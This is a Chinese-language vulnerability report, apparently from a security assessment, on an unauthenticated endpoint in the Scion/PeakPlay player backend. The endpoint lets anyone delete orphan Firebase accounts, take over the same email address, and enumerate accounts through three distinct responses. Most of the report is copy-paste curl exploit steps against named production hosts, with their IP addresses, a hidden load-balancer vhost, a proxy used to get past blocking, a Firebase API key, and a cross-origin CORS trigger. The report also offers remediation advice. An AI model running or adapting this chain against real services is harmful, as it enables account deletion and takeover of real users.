# Scion/PeakPlay 玩家后端：未鉴权 POST /player/integration/firebase/resync 删除孤儿 Firebase 账号 + 同邮箱抢占

## 漏洞定性
- 类别：unauthorized（未鉴权状态变更）；严重度：high
- 端点：POST /player/integration/firebase/resync（Fastify 玩家后端）
  - 生产 operator：api.production.rubyscion.tech（build 1.0.0-15590，公网 44.218.186.57）
  - 隐藏后端：api.peakplay.com（AWS ALB 44.206.54.23，Host 头 vhost，无公网 DNS）
- 核心问题：端点完全无需认证/会话，仅凭请求体里的一个 email 即执行状态变更——当该邮箱在目标
  Firebase 项目（scion-firebase-prod-players）中存在认证账号、但玩家库无对应玩家记录
  （"孤儿"账号：注册中断/只 signUp 未 register）时，返回 {"resolved":true} 并【永久删除】该
  Firebase 认证账号。
- 三态账号枚举 oracle：
  * 200 {"resolved":true}  → 孤儿账号，已被删除
  * 200 {"resolved":false} → 已有玩家记录，不受影响
  * 500 auth/user-not-found → Firebase 项目无此邮箱
- CORS 宽松：OPTIONS 预检 → 204，access-control-allow-origin: *，allow-headers: content-type,site-domain；
  任意第三方网页可在受害者浏览器中免凭据跨域触发枚举+删除。
- 完整攻击效果：删孤儿账号 → 同邮箱重新 signUp（拿全新 localId）→ /player/account/register 201
  → /player/session/open 得 sessionToken → GET /player/account 显示身份归属攻击者。影响边界：
  只有"无玩家记录的孤儿账号"可被删，已有玩家记录的真实玩家不受影响。

## 前置条件
- 无需任何认证/会话/凭据。
- 请求头必须带 Site-Domain: play.peakplay.com（或对应站点域）与浏览器 UA；缺失/非浏览器形态 → 400 Malformed。
- 网络：
  * api.production.rubyscion.tech 有公网 DNS（44.218.186.57），但 DC 出口可能不可达/被拦；
    实测需非 DC 家宽出口代理（HTTP CONNECT，如 116.196.150.180:17981）+ --resolve 固定 IP。
  * api.peakplay.com 无公网 DNS：--resolve play.peakplay.com:443:<ALB_IP> + -H 'Host: api.peakplay.com'。
- 复现只用目标 authconfig 公开下发的 Web apiKey 自建 @example.com 测试账号，不对真实用户做写操作。

## 复现步骤（可照抄）

### A. 生产 operator 资产（api.production.rubyscion.tech，finding 359）
```bash
HOST=api.production.rubyscion.tech
SITE=play.peakplay.com
UA='Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36'
PROXY='http://116.196.150.180:17981'   # 视出口环境而定；能直连则去掉
CURL="curl -sS --proxy $PROXY --resolve $HOST:443:44.218.186.57 -A $UA"

# 0) 零鉴权取 Firebase 玩家项目配置
$CURL "https://$HOST/player/session/authconfig?userType=player" -H "Site-Domain: $SITE"
# → 200 {"firebaseConfig":{"apiKey":"AIzaSyDz...","projectId":"scion-firebase-prod-players",...}}

KEY=AIzaSyDzndQfE2tJzH4lvoU5T5ZV4tdi9gfBwA0    # 步骤 0 返回值（公开 Web apiKey）
R=qa$(date +%s).$RANDOM@example.com             # 自建测试邮箱
PW='<TEST_PASSWORD>'

# 1) 自建"孤儿"账号：只 signUp，不 register
curl -sS "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d "{\"email\":\"$R\",\"password\":\"$PW\",\"returnSecureToken\":true}"
# → 200 {"localId":"<localId_A>","idToken":...}

# 2) 基线：确认账号可登录
curl -sS -o /dev/null -w '%{http_code}\n' \
  "https://identitytoolkit.googleapis.com/v1/accounts:signInWithPassword?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d "{\"email\":\"$R\",\"password\":\"$PW\",\"returnSecureToken\":true}"
# → 200

# 3) 核心：零凭据删除（不带 Authorization）
$CURL -X POST "https://$HOST/player/integration/firebase/resync" \
  -H "Site-Domain: $SITE" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$R\"}" -w '\n[HTTP %{http_code}]\n'
# → {"resolved":true}  [HTTP 200]        ← 已被永久删除

# 4) 删除生效判据
#    重发步骤 2 → 400 {"error":{...,"message":"INVALID_LOGIN_CREDENTIALS"}}
#    重发步骤 3 → 500 {"message":"There is no user record corresponding to the provided identifier.","code":"auth/user-not-found"}

# 5) 抢占：同邮箱重新 signUp（不带旧密码也行）
#    重发步骤 1 → 200 全新 localId_B（未返回 EMAIL_EXISTS）→ 删除不可逆 + 抢占成立
#    取响应里的 idToken 作为下一步 authKey

# 6) 业务注册 + 开会话
$CURL -X POST "https://$HOST/player/account/register" -H "Site-Domain: $SITE" \
  -H 'Content-Type: application/json' \
  -d "{\"authKey\":\"<idToken_B>\",\"name\":\"QA Takeover\",\"attribution\":{\"raw\":{\"url\":\"https://$SITE/\"}}}"
# → 201 {"accountCreated":true}

$CURL -X POST "https://$HOST/player/session/open" -H "Site-Domain: $SITE" \
  -H 'Content-Type: application/json' \
  -d "{\"authenticationMethod\":\"firebase\",\"firebaseToken\":\"<idToken_B>\",\"userType\":\"player\"}"
# → 200 {"sessionToken":"<SESSION_TOKEN>","refreshToken":"<REFRESH_TOKEN>",...}

$CURL "https://$HOST/player/account" -H "Site-Domain: $SITE" \
  -H "Authorization: Bearer <SESSION_TOKEN>"
# → 200 {"id":"<userUUID>","name":"QA Takeover","email":"$R",...}   ← 身份归属攻击者

# 7) 对照（影响边界，勿对真实用户操作）
#    对"已有玩家记录"的邮箱重发步骤 3 → 200 {"resolved":false}，随后 signInWithPassword 仍 200

# 8) CORS 跨域触发面
$CURL -i -X OPTIONS "https://$HOST/player/integration/firebase/resync" \
  -H 'Origin: https://evil.example' \
  -H 'Access-Control-Request-Method: POST' \
  -H 'Access-Control-Request-Headers: content-type,site-domain'
# → 204 access-control-allow-origin: *; allow-headers: content-type,site-domain
```

### B. 隐藏 vhost（api.peakplay.com，finding 217）
```bash
ALB=44.206.54.23
CURL="curl -sS --resolve play.peakplay.com:443:$ALB -A '<浏览器UA>'"
$CURL -H 'Host: api.peakplay.com' "https://play.peakplay.com/player/session/authconfig?userType=player"
$CURL -H 'Host: api.peakplay.com' -H 'Site-Domain: play.peakplay.com' \
  -H 'Content-Type: application/json' -X POST \
  -d '{"email":"<自建邮箱>"}' "https://play.peakplay.com/player/integration/firebase/resync"
# → 200 {"resolved":true}
```
api.peakplay.com 上曾用 4 个独立自建账号重复复现：删除前 localId WfCPI5Gd3TRCDwOez9VTMnR2iu53 →
resync {"resolved":true} → signIn 400 INVALID_LOGIN_CREDENTIALS → 再 resync 500 auth/user-not-found →
重 signUp 得全新 gDxZsZgSLWYDMmPY9rqwIHKb7bj1。

## 判据
| resync 响应 | 含义 |
|---|---|
| 200 {"resolved":true} | 存在孤儿 Firebase 账号，已被永久删除（状态变更成功） |
| 200 {"resolved":false} | 有玩家记录，账号不受影响（对照/边界） |
| 500 auth/user-not-found | Firebase 项目无此邮箱（枚举第三态） |
| 400 Malformed | 缺 Site-Domain 头 / UA 非浏览器形态 |

删除成立三连（缺一即证伪）：
1) resync 后同邮箱同密码 signIn → 400 INVALID_LOGIN_CREDENTIALS；
2) 再次 resync → 500 auth/user-not-found；
3) 同邮箱重新 signUp → 200 且 localId 与删除前不同（若 EMAIL_EXISTS 则未删除）。

## 失败时的常见原因
- 400 Malformed → 没带 Site-Domain（应与前端站点域一致，如 play.peakplay.com），或 UA 非浏览器。
- DNS/连接失败、403/520B awselb → 走错入口。api.peakplay.com 必须 --resolve 到 ALB + Host 头；
  api.production.rubyscion.tech 虽可公网解析，但 DC 出口可能被拦，需非 DC 出口或 --resolve 指定 44.218.186.57。
- 本地 fake-ip DNS（198.18.x.x）会伪装解析，先 DoH 交叉验证真实 IP。
- resolved:false → 该邮箱已有玩家记录，这是影响边界不是失败。
- resync 后 signIn 仍 200 / 重 signUp 返回 EMAIL_EXISTS → 删除未发生，结论证伪。
- register 500 REGISTER_FAILED → attribution.raw.url 缺失或格式不对。
- 会话换不到 → 检查 session/open 是否要求 userType=player 与 authenticationMethod=firebase。

## 已验证事实
- 生产 operator（finding 359，2026-11-07 04:00-04:25 CST，api.production.rubyscion.tech build 1.0.0-15590）：
  signUp localId ZqEowh1DNuVxrnmUkgSg7B0H6xB3 → 零凭据 resync 200 {"resolved":true} →
  signIn 400 → 再 resync 500 auth/user-not-found → 重 signUp 全新 localId
  U2byvTc3MZYfnGAEuIzkLYKFYJC2 → register 201 → session/open 200 (
  userUUID 29a9a2e3-2588-4c00-9014-cefb650d37d1, siteId 1f21998c-6dbb-44c9-818a-1fd28ecc0125) →
  GET /player/account 200 {"name":"QA 11968 Takeover"}。对照 200 {"resolved":false} 且 signIn 仍 200。
  OPTIONS → 204 ACAO:* + allow-headers content-type,site-domain。证据：data/tasks/36/i11968/。
- 隐藏后端（finding 217，2026-11-05 02:15-02:30 UTC，api.peakplay.com 经 ALB）：
  4 个独立自建账号同链复现，对照账号 {"resolved":false} 且 /player/account、/player/balance 前后一致。
  证据：i6239/。
- 两次全程仅操作自建 @example.com 测试账号，未对真实用户执行写操作。

## 修复方向
integration/* 纳入认证与授权（且删除类操作需二次确认/审核）；孤儿清理改异步任务+CORS 收紧
（不要 ACAO:*，只放行自有源）；三态响应归一化消除枚举 oracle。
